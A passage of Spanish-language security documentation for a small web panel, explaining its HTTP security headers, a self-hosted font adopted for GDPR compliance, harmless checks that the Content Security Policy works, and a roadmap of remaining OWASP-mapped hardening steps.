**Por qué se puede poner tan estricta:** desde el principio la web tiene **todo el JS en archivos `.js` y todo el CSS en `.css`**, sin `<script>` ni `style="…"` ni `onclick` dentro del HTML. Por eso no ha hecho falta `'unsafe-inline'` (que anularía casi toda la protección). Es una buena costumbre que conviene mantener: **no metas nunca JS o CSS dentro del HTML**, o la CSP lo bloqueará (y se verá un error en la consola, F12).

**Cuando se monte Grafana** habrá que añadir `frame-src https://<dirección de grafana>` (para poder meter **su** iframe en **nuestro** panel). 

### 15.3 Las demás
| Cabecera | Contra qué |
|---|---|
| `X-Content-Type-Options: nosniff` | Que el navegador no "adivine" el tipo de un archivo. Sin ella, un archivo de texto con código podría acabar ejecutándose como script (*MIME sniffing*, CWE-430) |
| `Referrer-Policy: same-origin` | Al pinchar un enlace a otra web, el navegador no le dice de qué página nuestra venía (evita filtrar rutas internas del panel) |
| `Permissions-Policy: camera=(), microphone=(), geolocation=()` | La web no usa cámara, micrófono ni ubicación: aunque se colara un script, no podría pedirlos |
| `Cache-Control: no-store` | En un ordenador compartido, después de cerrar sesión, el botón **Atrás** no puede enseñar las puertas o el panel del anterior (CWE-525) |
| Quitar `X-Powered-By` | PHP anunciaba su versión exacta (`X-Powered-By: PHP/8.2.x`). Es regalarle al atacante qué fallos conocidos (CVE) buscar. En el servidor real también se apaga en `php.ini` con `expose_php = Off` |

### 15.4 Fuente alojada en la propia web (sin Google Fonts)
**Amenaza:** privacidad (RGPD) y dependencia de terceros (*A08 Software and Data Integrity Failures*, CWE-829: incluir recursos de un origen que no controlas).
Con Google Fonts, **cada visita** pedía la fuente a los servidores de Google. El navegador le mandaba la **IP del visitante** (y la página de la que venía) sin que nadie se lo hubiera dicho. Un tribunal alemán (Múnich, enero de 2022) condenó a una web por esto: la IP es un dato personal y no hay base legal para dársela a Google solo por una fuente.
Además, si Google cambiara o sirviera mal ese archivo, nuestra web cargaría algo que no controlamos.

**Cómo lo hacemos:**
- Los archivos oficiales están en `web/assets/fonts/`, con su licencia libre (`OFL.txt`, SIL Open Font License: se puede alojar y redistribuir).
- Es una fuente **variable**: un solo archivo trae todos los grosores (400 a 800). Son dos trozos (~27 KB latín + ~22 KB latín extendido), y el navegador solo descarga el segundo si hace falta.
- `base.css`, apartado 0, los declara con `@font-face`. Las páginas ya no tienen ningún `<link>` a Google.
- La CSP se ha cerrado del todo: `style-src 'self'` y `font-src 'self'`. Ahora la web **no carga nada de ningún otro dominio**.

**Cómo comprobarlo** (hecho): F12 → *Red* (Network) → recargar. Todas las peticiones son a la propia web; la fuente es `assets/fonts/plus-jakarta-sans-latin.woff2`. En la consola:
```js
performance.getEntriesByType('resource').filter(r => !r.name.startsWith(location.origin))   // → []
```

### Cómo comprobarlo
```bash
curl -s -D - -o /dev/null http://localhost:8000/
```
Deben salir `Content-Security-Policy`, `X-Frame-Options`, etc., y **no** debe salir `X-Powered-By`.

**Prueba de que la CSP funciona** (hecha): con la sesión iniciada, en la consola (F12) se intentó colar un script:
```js
const s = document.createElement('script');
s.textContent = "window.__xss = 'SI'";
document.body.appendChild(s);
```
Resultado: el script **no se ejecutó** y la consola muestra `Executing inline script violates the following Content Security Policy directive 'script-src 'self''… The action has been blocked.`
Y la web sigue funcionando: fuente, estado de las puertas (`fetch` a `api/`) y apertura comprobados.

**Herramienta útil:** [securityheaders.com](https://securityheaders.com) analiza las cabeceras de una web publicada y le pone nota. Pruébala cuando esté en el servidor real.

**Ojo con HTTPS detrás del túnel:** HSTS (obligar a HTTPS) no se ha puesto aquí. Detrás de un túnel, PHP suele ver la conexión como `http` aunque el visitante use `https`, así que es mejor activarlo en el propio túnel. Lo mismo afecta a la cookie `Secure` (apartado 6): hay que revisarlo al instalar (apartado 16, paso 6).

---

## 16. Lo que falta (próximos pasos)

Se irán haciendo **uno a uno**, y cada uno se explicará aquí cuando esté hecho.

| Paso | Qué | Amenaza | Dónde |
|---|---|---|---|
| ✅ 1 | Sacar `database/` de la parte pública | A05 · CWE-538 | Hecho (apartado 1) |
| ✅ 2 | Cabeceras de seguridad (CSP, anti-*clickjacking*, nosniff…) | A05 · CWE-1021 / CWE-79 | Hecho (apartado 15) |
| ✅ 3 | Cerrar sesión por POST con token CSRF | A01 · CWE-352 | Hecho (apartado 8.1) |
| 4 | **Bloquear `includes/`** desde fuera | A05 | `.htaccess` (Apache) o config de Nginx: lo monta el compañero |
| 5 | **`php.ini` de producción**: `expose_php = Off` (no decir la versión de PHP), `display_errors = Off`, `session.gc_maxlifetime = 2592000` | A05 · CWE-200 | Servidor |
| 6 | **HTTPS obligatorio + HSTS** (que el navegador no vuelva a usar http). Comprobar también que la cookie de sesión sale con `Secure` detrás del túnel (PHP puede ver `http` aunque el visitante use `https`) | A02 · CWE-614 | Túnel / servidor + `sesion.php` |
| ✅ 7 | Límite de login por IP, leyendo la IP real del túnel solo si viene del túnel | A07 · CWE-307 / CWE-348 | Hecho (apartado 4.1). Al instalar: rellenar `PROXY_IPS` |
| 8 | **Privacidad**. ✅ Hecha la página `legal.php` (aviso legal, privacidad y cookies). ✅ Fuente alojada en la web (apartado 15.4). ✅ Purga automática: `accesos` a 1 año, bloqueos a 1 día (evento de MariaDB, apartado 13; al instalar, `event_scheduler = ON`). ✅ Anonimizar a quien ejerza el derecho de supresión (apartado 13.1) | RGPD | Hecho. Queda: exportar los datos de un usuario (derecho de acceso/portabilidad), hoy a mano |
| 9 | **Copias de seguridad** de la BD, cifradas y probadas | Disponibilidad | Servidor |

---

### Para seguir aprendiendo
- **OWASP Top 10 (2021)**: las 10 categorías que salen arriba (A01–A10).
- **OWASP Cheat Sheet Series**: guías prácticas de *Authentication*, *Session Management*, *CSRF Prevention*, *Forgot Password*, *Password Storage*…
- **OWASP ASVS**: lista de comprobación para verificar una aplicación (buena para un trabajo del máster: se puede revisar esta web contra el nivel 1).
- **CWE** (cwe.mitre.org): buscar los números de este documento para ver ejemplos y variantes.
